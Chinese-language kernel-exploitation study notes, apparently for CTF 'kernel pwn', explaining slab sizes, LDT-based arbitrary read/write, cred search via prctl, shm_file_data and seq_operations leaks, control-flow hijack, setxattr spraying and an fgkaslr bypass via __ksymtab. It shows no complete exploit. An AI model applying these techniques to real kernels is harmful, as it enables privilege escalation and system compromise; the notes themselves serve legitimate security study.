/* Maximum size for which we actually use a slab cache */
#define KMALLOC_MAX_CACHE_SIZE	(1UL << KMALLOC_SHIFT_HIGH)
/* Maximum order allocatable via the slab allocagtor */
#define KMALLOC_MAX_ORDER	(KMALLOC_SHIFT_MAX - PAGE_SHIFT)

/*
 * Kmalloc subsystem.
 */
#ifndef KMALLOC_MIN_SIZE
#define KMALLOC_MIN_SIZE (1 << KMALLOC_SHIFT_LOW)
#endif

/*
 * This restriction comes from byte sized index implementation.
 * Page size is normally 2^12 bytes and, in this case, if we want to use
 * byte sized index which can represent 2^8 entries, the size of the object
 * should be equal or greater to 2^12 / 2^8 = 2^4 = 16.
 * If minimum size of kmalloc is less than 16, we use it as minimum object
 * size and give up to use byte sized index.
 */
#define SLAB_OBJ_MIN_SIZE      (KMALLOC_MIN_SIZE < 16 ? \
                               (KMALLOC_MIN_SIZE) : 16)
```

可以看到slub和slob的最小obj大小都是8

slab的最小obj大小则是32

## Hardened Usercopy

在开启该保护后,针对`copy_from_user`和`copy_to_user`两个函数会多出不少检查

`copy_from_user`有如下检查

- 目标地址是否合法
- 目标地址是否在堆中
- 目标地址是否为slab中的object
- 目标地址是否非内核.text段内地址

`copy_to_user`有如下检查

- 源地址是否非内核.text段内地址

## ldt

ldt 即**局部段描述符表**(**Local Descriptor Table**)，其中存放着**进程的**段描述符，段寄存器当中存放着的段选择子便是段描述符表中段描述符的索引

定义如下(`/arch/x86/include/asm/mmu_context.h`)

```c
/*
 * ldt_structs can be allocated, used, and freed, but they are never
 * modified while live.
 */
struct ldt_struct {
	/*
	 * Xen requires page-aligned LDTs with special permissions.  This is
	 * needed to prevent us from installing evil descriptors such as
	 * call gates.  On native, we could merge the ldt_struct and LDT
	 * allocations, but it's not worth trying to optimize.
	 */
	struct desc_struct	*entries;
	unsigned int		nr_entries;

	/*
	 * If PTI is in use, then the entries array is not mapped while we're
	 * in user mode.  The whole array will be aliased at the addressed
	 * given by ldt_slot_va(slot).  We use two slots so that we can allocate
	 * and map, and enable a new LDT without invalidating the mapping
	 * of an older, still-in-use LDT.
	 *
	 * slot will be -1 if this LDT doesn't have an alias mapping.
	 */
	int			slot;
};
```

结构体大小是`0x10`,slub中会在`kmalloc-16`申请,slab则会在`kmalloc-32`申请

entries指向一个数组

nr_entries记录着数组的数量

`struct desc_struct`即使段描述符,定义如下(`/arch/x86/include/asm/desc_defs.h`),暂时不管他

```c
/* 8 byte segment descriptor */
struct desc_struct {
	u16	limit0;
	u16	base0;
	u16	base1: 8, type: 4, s: 1, dpl: 2, p: 1;
	u16	limit1: 4, avl: 1, l: 1, d: 1, g: 1, base2: 8;
} __attribute__((packed));
```

 desc_struct结构体

**高 32 位**

| 31~24 | 23 | 22 | 21 | 20 | 19~16 | 15 | 14~13 | 12 | 11~8 | 7~0 |
| --- | --- | --- | --- | --- | --- | --- | --- | --- | --- | --- |
| 段基址的 31~24 位 | G | D/B | L | AVL | 段界限的 19 ~16 位 | P | DPL | S | TYPE | 段基址的 23~16 位 |

- G (ranularity)：段粒度大小，4 KB（1） / 1B （0）
- D/B：对代码段而言为D位，对数据段而言为B位；该位为1表示有效操作数为32位，0则为16位
- L：是否为64位段描述符，1为是
- AVL：available位，暂且无用
- P：即 present，用以标识该段在内存中是否存在，1为存在
- DPL：Descriptor Priviledge Level，即特权级别，00 对应 ring 0，11 对应 ring 3
- S：是否为**系统段**，0表示系统段，1表示非系统段
- TYPE：段类型

其中，对于段的 TYPE 字段说明如下（下表摘自《操作系统真象还原》）：

- 系统段

| 段类型 | 3 | 2 | 1 | 0 | 说明 |
| --- | --- | --- | --- | --- | --- |
| 未定义 | 0 | 0 | 0 | 0 | 保留 |
| 可用的 80286 TSS | 0 | 0 | 0 | 1 | 仅限 286 的任务状态段 |
| LDT | 0 | 0 | 1 | 0 | 局部描述符表 |
| 忙碌的 80286 TSS | 0 | 0 | 1 | 1 | 仅限 286， 其中第一位由CPU设置 |
| 80286 调用门 | 0 | 1 | 0 | 0 | 仅限 286 |
| 任务门 | 0 | 1 | 0 | 1 | 在现在操作系统中已很少用到 |
| 80286 中断门 | 0 | 1 | 1 | 0 | 仅限 286 |
| 80286 陷阱门 | 0 | 1 | 1 | 1 | 仅限 286 |
| 未定义 | 1 | 0 | 0 | 0 | 保留 |
| 可用的 80386 TSS | 1 | 0 | 0 | 1 | 386 以上 CPU 的 TSS |
| 未定义 | 1 | 0 | 1 | 0 | 保留 |
| 忙碌的 80386 TSS | 1 | 0 | 1 | 1 | 386 以上 CPU 的 TSS，第一位由CPU设置 |
| 80386 调用门 | 1 | 1 | 0 | 0 | 386 以上 CPU 的调用门 |
| 未定义 | 1 | 1 | 0 | 1 | 保留 |
| 中断门 | 1 | 1 | 1 | 0 | 386 以上 CPU 的中断门 |
| 陷阱门 | 1 | 1 | 1 | 1 | 386 以上 CPU 的陷阱门 |

- 非系统段

| 段类型 | X | C | R | A | 说明 |
| --- | --- | --- | --- | --- | --- |
| 代码段 | 1 | 0 | 0 | * | 只执行代码段 |
|  | 1 | 0 | 1 | * | 可执行、可读代码段 |
|  | 1 | 1 | 0 | * | 可执行、一致性代码段 |
|  | 1 | 1 | 1 | * | 可读、可执行、一致性代码段 |

| 段类型 | X | E | W | A | 说明 |
| --- | --- | --- | --- | --- | --- |
| 数据段 | 1 | 0 | 0 | * | 只读数据段 |
|  | 1 | 0 | 1 | * | 可读写数据段 |
|  | 1 | 1 | 0 | * | 只读、向下扩展数据段 |
|  | 1 | 1 | 1 | * | 可读写、向下扩展数据段 |

通常情况下数据段向高地址增长，对于标识了E（xtend）位的数据段则向低地址增长（比如说栈段就是这样一个数据段）

**低 32 位**

| 31~16 | 15~0 |
| --- | --- |
| 段基址的 15~0 位 | 段界限的 15~0 位 |

段基址 32 位，段界限为 20 位，其所能够表示的地址范围为：

```
段基址 + （段粒度大小 x （段界限+1）） - 1
```

Linux 提供 `modify_ldt` 系统调用，通过该系统调用可以**获取或修改当前进程的 LDT**

```c
SYSCALL_DEFINE3(modify_ldt, int , func , void __user * , ptr ,
		unsigned long , bytecount)
{
	int ret = -ENOSYS;

	switch (func) {
	case 0:
		ret = read_ldt(ptr, bytecount);
		break;
	case 1:
		ret = write_ldt(ptr, bytecount, 1);
		break;
	case 2:
		ret = read_default_ldt(ptr, bytecount);
		break;
	case 0x11:
		ret = write_ldt(ptr, bytecount, 0);
		break;
	}
	/*
	 * The SYSCALL_DEFINE() macros give us an 'unsigned long'
	 * return type, but tht ABI for sys_modify_ldt() expects
	 * 'int'.  This cast gives us an int-sized value in %rax
	 * for the return code.  The 'unsigned' is necessary so
	 * the compiler does not try to sign-extend the negative
	 * return codes into the high half of the register when
	 * taking the value from int->long.
	 */
	return (unsigned int)ret;
}
```

### read_ldt

```c
static int read_ldt(void __user *ptr, unsigned long bytecount)
{
	struct mm_struct *mm = current->mm;
	unsigned long entries_size;
	int retval;

	down_read(&mm->context.ldt_usr_sem);

	if (!mm->context.ldt) {
		retval = 0;
		goto out_unlock;
	}

	if (bytecount > LDT_ENTRY_SIZE * LDT_ENTRIES)
		bytecount = LDT_ENTRY_SIZE * LDT_ENTRIES;

	entries_size = mm->context.ldt->nr_entries * LDT_ENTRY_SIZE;
	if (entries_size > bytecount)
		entries_size = bytecount;

	if (copy_to_user(ptr, mm->context.ldt->entries, entries_size)) {
		retval = -EFAULT;
		goto out_unlock;
	}

	if (entries_size != bytecount) {
		/* Zero-fill the rest and pretend we read bytecount bytes. */
		if (clear_user(ptr + entries_size, bytecount - entries_size)) {
			retval = -EFAULT;
			goto out_unlock;
		}
	}
	retval = bytecount;

out_unlock:
	up_read(&mm->context.ldt_usr_sem);
	return retval;
}
```

其中两个常量宏的定义如下

```c
/* Maximum number of LDT entries supported. */
#define LDT_ENTRIES	8192
/* The size of each LDT entry. */
#define LDT_ENTRY_SIZE	8
```

重点看

```c
if (copy_to_user(ptr, mm->context.ldt->entries, entries_size)) {
	retval = -EFAULT;
	goto out_unlock;
}
```

如果我们能够修改ldt结构的entries结构,便能够做到任意读

并且copy_from_user和copy_to_user的返回值均是未成功copy的数量,可以以此判断是否命中

#### 大范围搜索内存

不过就算read_ldt能够帮助我们搜索内存,但是仍然无法完全避免`hardened usercopy`的影响

但观察 fork 系统调用的源码，我们可以发现如下执行链：

```c
sys_fork()
    kernel_clone()
        copy_process()
            copy_mm()
                dup_mm()
                    dup_mmap()
                        arch_dup_mmap()
                            ldt_dup_context()
```

ldt_dup_context() 定义于 `arch/x86/kernel/ldt.c` 中，逻辑如下：

```c
/*
 * Called on fork from arch_dup_mmap(). Just copy the current LDT state,
 * the new task is not running, so nothing can be installed.
 */
int ldt_dup_context(struct mm_struct *old_mm, struct mm_struct *mm)
{
    //...

    memcpy(new_ldt->entries, old_mm->context.ldt->entries,
           new_ldt->nr_entries * LDT_ENTRY_SIZE);

       //...
}
```

其中`new_ldt->nr_entries`由`old_ldt->nr_entries`赋值

在这里会通过 memcpy 将父进程的 ldt->entries 拷贝给子进程，**是完全处在内核中的操作**,因此能够绕过`hardened usercopy`的检查

当父进程设置目标地址后,再打开子进程,便会将目标地址处的内容复制到子进程的ldt中,之后再使用read_ldt便能够直接读取

### write_ldt

```c
static int write_ldt(void __user *ptr, unsigned long bytecount, int oldmode)
{
	struct mm_struct *mm = current->mm;
	struct ldt_struct *new_ldt, *old_ldt;
	unsigned int old_nr_entries, new_nr_entries;
	struct user_desc ldt_info;
	struct desc_struct ldt;
	int error;

	error = -EINVAL;
	if (bytecount != sizeof(ldt_info))
		goto out;
	error = -EFAULT;
	if (copy_from_user(&ldt_info, ptr, sizeof(ldt_info)))
		goto out;

	error = -EINVAL;
	if (ldt_info.entry_number >= LDT_ENTRIES)
		goto out;
	if (ldt_info.contents == 3) {
		if (oldmode)
			goto out;
		if (ldt_info.seg_not_present == 0)
			goto out;
	}

	if ((oldmode && !ldt_info.base_addr && !ldt_info.limit) ||
	    LDT_empty(&ldt_info)) {
		/* The user wants to clear the entry. */
		memset(&ldt, 0, sizeof(ldt));
	} else {
		if (!IS_ENABLED(CONFIG_X86_16BIT) && !ldt_info.seg_32bit) {
			error = -EINVAL;
			goto out;
		}

		fill_ldt(&ldt, &ldt_info);
		if (oldmode)
			ldt.avl = 0;
	}

	if (down_write_killable(&mm->context.ldt_usr_sem))
		return -EINTR;

	old_ldt       = mm->context.ldt;
	old_nr_entries = old_ldt ? old_ldt->nr_entries : 0;
	new_nr_entries = max(ldt_info.entry_number + 1, old_nr_entries);

	error = -ENOMEM;
	new_ldt = alloc_ldt_struct(new_nr_entries);
	if (!new_ldt)
		goto out_unlock;

	if (old_ldt)
		memcpy(new_ldt->entries, old_ldt->entries, old_nr_entries * LDT_ENTRY_SIZE);

	new_ldt->entries[ldt_info.entry_number] = ldt;
	finalize_ldt_struct(new_ldt);

	/*
	 * If we are using PTI, map the new LDT into the userspace pagetables.
	 * If there is already an LDT, use the other slot so that other CPUs
	 * will continue to use the old LDT until install_ldt() switches
	 * them over to the new LDT.
	 */
	error = map_ldt_struct(mm, new_ldt, old_ldt ? !old_ldt->slot : 0);
	if (error) {
		/*
		 * This only can fail for the first LDT setup. If an LDT is
		 * already installed then the PTE page is already
		 * populated. Mop up a half populated page table.
		 */
		if (!WARN_ON_ONCE(old_ldt))
			free_ldt_pgtables(mm);
		free_ldt_struct(new_ldt);
		goto out_unlock;
	}

	install_ldt(mm, new_ldt);
	unmap_ldt_struct(mm, old_ldt);
	free_ldt_struct(old_ldt);
	error = 0;

out_unlock:
	up_write(&mm->context.ldt_usr_sem);
out:
	return error;
}
```

我们主要关注

```c
new_ldt = alloc_ldt_struct(new_nr_entries);
if (!new_ldt)
	goto out_unlock;
if (old_ldt)
	memcpy(new_ldt->entries, old_ldt->entries, old_nr_entries * LDT_ENTRY_SIZE);
new_ldt->entries[ldt_info.entry_number] = ldt;
```

`new_ldt`是新申请出来的object,在alloc之后memcpy之前有一个窗口期,若是我么能够在这期间竞争修改`new_ldt->entries`,那么便能够做到任意写,不过这个窗口期比较短,实际运用成功率较低

但我们还可以注意到`new_ldt->entries[ldt_info.entry_number] = ldt;`这一句,memcpy函数拷贝的长度是`old_nr_entries * LDT_ENTRY_SIZE`

这个数据量相对较大,那么如果能够在memcpy函数执行的过程中通过竞争修改`new_ldt->entries`,也能够做到小范围的任意写

至于任意写的值其实也并不是完全受我们控制,不过可以根据我们传入的结构体,在一定程度上进行控制(具体可以看这个函数的完整流程)

我们需要传入的结构体的定义如下,新的ldt一定程度上受这个结构体控制,可以根据要求更改

```c
/*
 * Note on 64bit base and limit is ignored and you cannot set DS/ES/CS
 * not to the default values if you still want to do syscalls. This
 * call is more for 32bit mode therefore.
 */
struct user_desc {
	unsigned int  entry_number;
	unsigned int  base_addr;
	unsigned int  limit;
	unsigned int  seg_32bit:1;
	unsigned int  contents:2;
	unsigned int  read_exec_only:1;
	unsigned int  limit_in_pages:1;
	unsigned int  seg_not_present:1;
	unsigned int  useable:1;
#ifdef __x86_64__
	/*
	 * Because this bit is not present in 32-bit user code, user
	 * programs can pass uninitialized values here.  Therefore, in
	 * any context in which a user_desc comes from a 32-bit program,
	 * the kernel must act as though lm == 0, regardless of the
	 * actual value.
	 */
	unsigned int  lm:1;
#endif
};
```

## 内存搜索cred

在task_struct中有一个成员comm

```c
struct task_struct {

    //...

    /* Process credentials: */

    /* Tracer's credentials at attach: */
    const struct cred __rcu        *ptracer_cred;

    /* Objective and real subjective task credentials (COW): */
    const struct cred __rcu        *real_cred;

    /* Effective (overridable) subjective task credentials (COW): */
    const struct cred __rcu        *cred;

#ifdef CONFIG_KEYS
    /* Cached requested key. */
    struct key            *cached_requested_key;
#endif

    /*
     * executable name, excluding path.
     *
     * - normally initialized setup_new_exec()
     * - access it with [gs]et_task_comm()
     * - lock it with task_lock()
     */
    char                comm[TASK_COMM_LEN];

    struct nameidata        *nameidata;

    //...
};
```

其是该进程的名字且其位置刚好在 cred 附近，我们只需要从 `page_offset_base` 开始找当前进程的名字便能够找到当前进程的 task_struct

而通过prctl系统调用能够修改进程的名字

`prctl(PR_SET_NAME,"new_process_name")`

在具有内存搜索能力之后,只需要找到这个便能快速确定cred地址

## 逆向边角料

很多时候由于gcc优化或者别的什么原因

kmalloc会变成`kmem_cache_alloc(kmalloc_caches[5], 6291648LL);`这样

可以按照`/mm/slab_common.c`文件中的下列信息比对,获取申请大小

```c
const struct kmalloc_info_struct kmalloc_info[] __initconst = {
	INIT_KMALLOC_INFO(0, 0),
	INIT_KMALLOC_INFO(96, 96),
	INIT_KMALLOC_INFO(192, 192),
	INIT_KMALLOC_INFO(8, 8),
	INIT_KMALLOC_INFO(16, 16),
	INIT_KMALLOC_INFO(32, 32),
	INIT_KMALLOC_INFO(64, 64),
	INIT_KMALLOC_INFO(128, 128),
	INIT_KMALLOC_INFO(256, 256),
	INIT_KMALLOC_INFO(512, 512),
	INIT_KMALLOC_INFO(1024, 1k),
	INIT_KMALLOC_INFO(2048, 2k),
	INIT_KMALLOC_INFO(4096, 4k),
	INIT_KMALLOC_INFO(8192, 8k),
	INIT_KMALLOC_INFO(16384, 16k),
	INIT_KMALLOC_INFO(32768, 32k),
	INIT_KMALLOC_INFO(65536, 64k),
	INIT_KMALLOC_INFO(131072, 128k),
	INIT_KMALLOC_INFO(262144, 256k),
	INIT_KMALLOC_INFO(524288, 512k),
	INIT_KMALLOC_INFO(1048576, 1M),
	INIT_KMALLOC_INFO(2097152, 2M)
};
```

## shm_file_data

这个结构体主要是用于泄露内核基址的

```c
struct shm_file_data {
	int id;
	struct ipc_namespace *ns;
	struct file *file;
	const struct vm_operations_struct *vm_ops;
};
```

大小为`0x20`,从kmalloc-32中分配

其中的 ns字段和vm_ops字段皆指向内核的`.text`段中

file字段位于内核线性映射区,能够泄露内核堆地址

有四个相关函数`shmget`、`shmat`、`shmctl`、`shmdt`

### 分配

使用 `shmget` 系统调用可以获得一个共享内存对象，随后要使用 `shmat` 系统调用将共享内存对象映射到进程的地址空间

**shmget**

```c
SYSCALL_DEFINE3(shmget, key_t, key, size_t, size, int, shmflg)
{
	return ksys_shmget(key, size, shmflg);
}
```

一般这样调用,key可以是任意整型,返回一个shmid

`shm_id = shmget(114514, 0x1000, SHM_R | SHM_W | IPC_CREAT);`

**shmat**

```c
SYSCALL_DEFINE3(shmat, int, shmid, char __user *, shmaddr, int, shmflg)
{
	unsigned long ret;
	long err;

	err = do_shmat(shmid, shmaddr, shmflg, &ret, SHMLBA);
	if (err)
		return err;
	force_successful_syscall_return();
	return (long)ret;
}
```

在do_shmat中会分配一个shm_file_data结构体

```c
long do_shmat(int shmid, char __user *shmaddr, int shmflg,
          ulong *raddr, unsigned long shmlba)
{
//...

    struct shm_file_data *sfd;

//...

    sfd = kzalloc(sizeof(*sfd), GFP_KERNEL);
//...
    file->private_data = sfd;
```

### 释放

`shmdt` 系统调用用以断开与共享内存对象的连接，观察其源码，发现其会调用 `ksys_shmdt()` 函数，注意到如下调用链：

```
SYS_shmdt()
    ksys_shmdt()
        do_munmap()
            remove_vma_list()
                remove_vma()
```

其中有着这样一条代码：

```c
static struct vm_area_struct *remove_vma(struct vm_area_struct *vma)
{
    struct vm_area_struct *next = vma->vm_next;

    might_sleep();
    if (vma->vm_ops && vma->vm_ops->close)
        vma->vm_ops->close(vma);
    //...
```

在这里调用了该 vma 的 vm_ops 对应的 close 函数，我们将目光重新放回共享内存对应的 vma 的初始化的流程当中，在 shmat() 中注意到如下逻辑：

```c
long do_shmat(int shmid, char __user *shmaddr, int shmflg,
          ulong *raddr, unsigned long shmlba)
{
//...
sfd = kzalloc(sizeof(*sfd), GFP_KERNEL);
    if (!sfd) {
        fput(base);
        goto out_nattch;
    }

    file = alloc_file_clone(base, f_flags,
              is_file_hugepages(base) ?
                &shm_file_operations_huge :
                &shm_file_operations);
```

在这里调用了 `alloc_file_clone()` 函数，其会调用 `alloc_file()` 函数将第三个参数赋值给新的 file 结构体的 f_op 域，在这里是 `shm_file_operations` 或 `shm_file_operations_huge`，定义于 `/ipc/shm.c` 中，如下：

```c
static const struct file_operations shm_file_operations = {
    .mmap        = shm_mmap,
    .fsync        = shm_fsync,
    .release    = shm_release,
    .get_unmapped_area    = shm_get_unmapped_area,
    .llseek        = noop_llseek,
    .fallocate    = shm_fallocate,
};

/*
 * shm_file_operations_huge is now identical to shm_file_operations,
 * but we keep it distinct for the sake of is_file_shm_hugepages().
 */
static const struct file_operations shm_file_operations_huge = {
    .mmap        = shm_mmap,
    .fsync        = shm_fsync,
    .release    = shm_release,
    .get_unmapped_area    = shm_get_unmapped_area,
    .llseek        = noop_llseek,
    .fallocate    = shm_fallocate,
};
```

在这里对于关闭 shm 文件，对应的是 `shm_release` 函数，如下：

```c
static int shm_release(struct inode *ino, struct file *file)
{
    struct shm_file_data *sfd = shm_file_data(file);

    put_ipc_ns(sfd->ns);
    fput(sfd->file);
    shm_file_data(file) = NULL;
    kfree(sfd);
    return 0;
}
```

即当我们进行 shmdt 系统调用时便可以释放 `shm_file_data` 结构体

## setxattr

**setxattr**是一个系统调用允许进程设置文件系统对象的扩展属性，但在 kernel pwn 当中这同样是一个十分有用的系统调用，利用这个系统调用，我们可以进行内核空间中任意大小的 object 的分配，**通常需要配合 userfaultfd 系统调用**完成进一步的利用

**任意大小 object 分配(GFP_KERNEL)& 释放**

观察 setxattr 源码，发现如下调用链：

```
SYS_setxattr()
    path_setxattr()
        setxattr()
```

在 `setxattr()` 函数中有如下逻辑：

```c
static long
setxattr(struct dentry *d, const char __user *name, const void __user *value,
     size_t size, int flags)
{
    //...
        kvalue = kvmalloc(size, GFP_KERNEL);
        if (!kvalue)
            return -ENOMEM;
        if (copy_from_user(kvalue, value, size)) {

    //,..

    kvfree(kvalue);

    return error;
}
```

这里的 value 和 size 都是由我们来指定的，即**我们可以分配任意大小的 object 并向其中写入内容，之后该对象会被释放掉**

使用时按照以下格式,其中第一个字符串需要是本进程的文件名,第二个字符串任意

```c
setxattr("/tmp/exp", "abcdefg", &buf,len,0);
```

## seq_file

**序列文件接口**（Sequence File Interface）是针对 procfs 默认操作函数每次只能读取一页数据从而难以处理较大 proc 文件的情况下出现的，其为内核编程提供了更为友好的接口

`seq_file` 结构体定义于`/include/linux/seq_file.h`

```c
struct seq_file {
    char *buf;
    size_t size;
    size_t from;
    size_t count;
    size_t pad_until;
    loff_t index;
    loff_t read_pos;
    struct mutex lock;
    const struct seq_operations *op;
    int poll_event;
    const struct file *file;
    void *private;
};
```

但这个结构体是通过`seq_open()` 使用kzalloc从单独的`seq_file_cache`分配的,我们很难进行操控

不过其中的函数表成员 op 在打开文件时通过 kmalloc 进行动态分配

为了更进一步简化内核接口的实现，seq_file 接口提供了 single_open() 这个简化的初始化 file 的函数，其定义于 `fs/seq_file.c` 中，如下：

```c
int single_open(struct file *file, int (*show)(struct seq_file *, void *),
        void *data)
{
    struct seq_operations *op = kmalloc(sizeof(*op), GFP_KERNEL_ACCOUNT);
    int res = -ENOMEM;

    if (op) {
        op->start = single_start;
        op->next = single_next;
        op->stop = single_stop;
        op->show = show;
        res = seq_open(file, op);
        if (!res)
            ((struct seq_file *)file->private_data)->private = data;
        else
            kfree(op);
    }
    return res;
}
EXPORT_SYMBOL(single_open);
```

seq_operations定义于 `/include/linux/seq_file.h` 当中，只定义了四个函数指针，如下：

```c
struct seq_operations {
    void * (*start) (struct seq_file *m, loff_t *pos);
    void (*stop) (struct seq_file *m, void *v);
    void * (*next) (struct seq_file *m, void *v, loff_t *pos);
    int (*show) (struct seq_file *m, void *v);
};
```

其会从kmalloc-32中申请obj

### 分配与释放

前面我们得知通过 single_open() 函数可以分配 seq_operations 结构体，阅读内核源码，我们注意到存在如下调用链：

```
stat_open()        <--- stat_proc_ops.proc_open
    single_open_size()
        single_open()
```

注意到 stat_open() 为 procfs 中的 stat 文件对应的 proc_ops 函数表中 open 函数对应的默认函数指针，在内核源码 `fs/proc/stat.c` 中有如下定义：

```c
static const struct proc_ops stat_proc_ops = {
    .proc_flags    = PROC_ENTRY_PERMANENT,
    .proc_open    = stat_open,
    .proc_read_iter    = seq_read_iter,
    .proc_lseek    = seq_lseek,
    .proc_release    = single_release,
};

static int __init proc_stat_init(void)
{
    proc_create("stat", 0, NULL, &stat_proc_ops);
    return 0;
}
fs_initcall(proc_stat_init);
```

即该文件对应的是 `/proc/id/stat` 文件，那么只要我们打开 `proc/self/stat` 文件便能分配到新的 seq_operations 结构体

对应地，在定义于 `fs/seq_file.c` 中的 `single_release()` 为 stat 文件的 proc_ops 的默认 release 指针，其会释放掉对应的 seq_operations 结构体，故我们只需要关闭文件即可释放该结构体

### 利用

**数据泄露**

seq_operations 结构体中有着四个内核指针,若能泄露则可获得内核`.text`的基址

**劫持内核执行流**

当我们 read 一个 stat 文件时，内核会调用其 proc_ops 的 `proc_read_iter` 指针，其默认值为 `seq_read_iter()` 函数，定义于 `fs/seq_file.c` 中，注意到有如下逻辑：

```c
ssize_t seq_read_iter(struct kiocb *iocb, struct iov_iter *iter)
{
    struct seq_file *m = iocb->ki_filp->private_data;
    //...
    p = m->op->start(m, &m->index);
    //...
```

即其会调用 seq_operations 中的 start 函数指针，那么**我们只需要控制 seq_operations->start 后再读取对应 stat 文件便能控制内核执行流**

`read(seq_fd,buf,10)`

## cpu绑定

slub allocator 会优先从当前核心的 `kmem_cache_cpu` 中进行内存分配，在多核架构下存在多个 `kmem_cache_cpu` ，由于进程调度算法会保持核心间的负载均衡，因此我们的 exp 进程可能会被在不同的核心上运行，这也就导致了利用过程中 kernel object 的分配有可能会来自不同的 `kmem_cache_cpu` ，这使得利用模型变得复杂，也降低了漏洞利用的成功率

因此为了保证漏洞利用的稳定，**需要将进程绑定到特定的某个 CPU 核心上**，这样 slub allocator 的模型对我们而言便简化成了 `kmem_cache_node + kmem_cache_cpu` ，我们也能更加方便地进行漏洞利用

```c
#define _GNU_SOURCE
#include <sched.h>

/* to run the exp on the specific core only */
void bind_cpu(int core)
{
    cpu_set_t cpu_set;

    CPU_ZERO(&cpu_set);
    CPU_SET(core, &cpu_set);
    sched_setaffinity(getpid(), sizeof(cpu_set), &cpu_set);
}
```

## fgkaslr

即Function Granular KASLR,参考([Function Granular KASLR](https://lwn.net/Articles/877487/))

传统的kaslr具有以下2个缺点:

1. 低熵,针对代码段随机化粒度较小,运气好几百次就能够爆破出来
2. 只要泄露出一个地址,那么所有的地址都会被暴露

fgkaslr可以看作是kaslr的plus版,它在函数级粒度上随机化地址空间的布局

其依赖于GCC可以选择将函数放入单独的`.text`部分,在开启fgkasalr后任何用 C 编写且不存在于特殊输入部分的内容都是随机的,被单独归为`.text.*`。当然如果是直接用汇编写的,那么依然会被保留在`.text`

> The boot kernel was modified to parse the vmlinux elf file after
> decompression to check for our interesting symbols that we kept, and to
> look for any .text. *sections to randomize. The consolidated .text section
> is skipped and not moved. The sections are shuffled randomly, and copied
> into memory following the .text section in a new random order. The existing
> code which updated relocation addresses was modified to account for
> not just a fixed delta from the load address, but the offset that the function
> section was moved to. This requires inspection of each address to see if
> it was impacted by a randomization. We use a bsearch to make this less
> horrible on performance. Any tables that need to be modified with new
> addresses or resorted are updated using the symbol addresses parsed from the
> elf symbol table.引导内核被修改为在解压后解析 vmlinux elf 文件，以检查我们保留的有趣符号，并查找任何要随机化的 .text.* 部分。合并的 .text 部分将被跳过且不会移动。这些部分被随机打乱，并以新的随机顺序复制到 .text 部分之后的内存中。更新重定位地址的现有代码经过修改，不仅考虑了加载地址的固定增量，还考虑了函数部分移动到的偏移量。这需要检查每个地址以查看它是否受到随机化的影响。我们使用 bsearch 来减少这种对性能的影响。任何需要用新地址修改或重新排序的表都使用从 elf 符号表解析的符号地址进行更新。In order to hide our new layout, symbols reported through /proc/kallsyms
> will be sorted by name alphabetically rather than by address.为了隐藏我们的新布局，通过 /proc/kallsyms 报告的符号将按名称字母顺序而不是地址排序。

随机化判断逻辑

```c
/*
    linux/arch/x86/boot/compressed/fgkaslr.c
*/
void layout_randomized_image(void *output, Elf64_Ehdr *ehdr, Elf64_Phdr *phdrs)
{
    ...
    shnum = ehdr->e_shnum; //获取节区的数量
    shstrndx = ehdr->e_shstrndx; //获取字符串的索引
    ...
    /* we are going to need to allocate space for the section headers */
    sechdrs = malloc(sizeof(*sechdrs) * shnum); //开辟一段空间用于防止节区头部
    if (!sechdrs)
        error("Failed to allocate space for shdrs");

    sections = malloc(sizeof(*sections) * shnum); //开辟一段空间用户防止节区的内容
    if (!sections)
        error("Failed to allocate space for section pointers");

    memcpy(sechdrs, output + ehdr->e_shoff,
          sizeof(*sechdrs) * shnum); //拷贝头部数据

    /* we need to allocate space for the section string table */
    s = &sechdrs[shstrndx]; //获取节区名

    secstrings = malloc(s->sh_size); //开辟一段空间用于防止节区名称
    if (!secstrings)
        error("Failed to allocate space for shstr");

    memcpy(secstrings, output + s->sh_offset, s->sh_size); //拷贝节区名称

    /*
     * now we need to walk through the section headers and collect the
     * sizes of the .text sections to be randomized.
     */
    for (i = 0; i < shnum; i++) { //遍历节区，选择需要重定位的节区
        s = &sechdrs[i];
        sname = secstrings + s->sh_name;

        if (s->sh_type == SHT_SYMTAB) { //遇到符号节区跳过
            /* only one symtab per image */
            if (symtab)
                error("Unexpected duplicate symtab");

            symtab = malloc(s->sh_size);
            if (!symtab)
                error("Failed to allocate space for symtab");

            memcpy(symtab, output + s->sh_offset, s->sh_size);
            num_syms = s->sh_size / sizeof(*symtab);
            continue;
        }
        ...
        if (!strcmp(sname, ".text")) { //第一个.text的节区直接跳过
            if (text)
                error("Unexpected duplicate .text section");
            text = s;
            continue;
        }

        if (!strcmp(sname, ".data..percpu")) { //遇到.data..precpu的节区也直接跳过
            /* get start addr for later */
            percpu = s;
            continue;
        }

        if (!(s->sh_flags & SHF_ALLOC) ||
            !(s->sh_flags & SHF_EXECINSTR) ||
            !(strstarts(sname, ".text"))) //若一个节区具有SHF_ALLOC与SHF_EXECINSTR的标志位，并且节区名的前缀属于.text则会进行细粒度的地址随机化
            continue;

        sections[num_sections] = s; //剩余的节区都放置到新开辟的空间中，进行细粒度的地址随机化
        num_sections++;
    }
    sections[num_sections] = NULL;
    sections_size = num_sections;
    ...
}
```

可以看到，只有同时满足以下条件的节区才会参与随机化

- 节区名符合 `.text.*`
- section flags 中包含`SHF_ALLOC`
- section flags 中包含`SHF_EXECINSTR`

不过好在`.text`中就有很多可以利用的gadget,可以将其弱化为kaslr

### __ksymtab

fgkaslr会提供`__ksymtab`表以支持随机化,而`__ksymtab`又是不随机化的,所以可以通过其泄露地址

**ksymtab 中每个记录项的名字的格式为 `**ksymtab_func_name`，以`prepare_kernel_cred`为例，对应的记录项的名字为`__ksymtab_prepare_kernel_cred`，因此，我们可以直接通过该名字在 IDA 里找到对应的位置，如下

```
__ksymtab:FFFFFFFF81F8D4FC __ksymtab_prepare_kernel_cred dd 0FF5392F4h
__ksymtab:FFFFFFFF81F8D500                 dd 134B2h
__ksymtab:FFFFFFFF81F8D504                 dd 1783Eh
```

`__ksymtab` 每一项的结构为

```c
struct kernel_symbol {
    int value_offset;
    int name_offset;
    int namespace_offset;
};
```

第一个表项记录了重定位表项相对于当前地址的偏移。那么，`prepare_kernel_cred` 的地址应该为 `0xFFFFFFFF81F8D4FC-(2**32-0xFF5392F4)=0xffffffff814c67f0`。实际上也确实如此。

```
.text.prepare_kernel_cred:FFFFFFFF814C67F0                 public prepare_kernel_cred
.text.prepare_kernel_cred:FFFFFFFF814C67F0 prepare_kernel_cred proc near
```

## cpu_entry_area mapping

在内核官方文档给出的虚拟内存布局中,有这么一个区域

```
fffffe0000000000 |   -2    TB | fffffe7fffffffff |  0.5 TB | cpu_entry_area mapping
```

这里找到了一些相关的资料

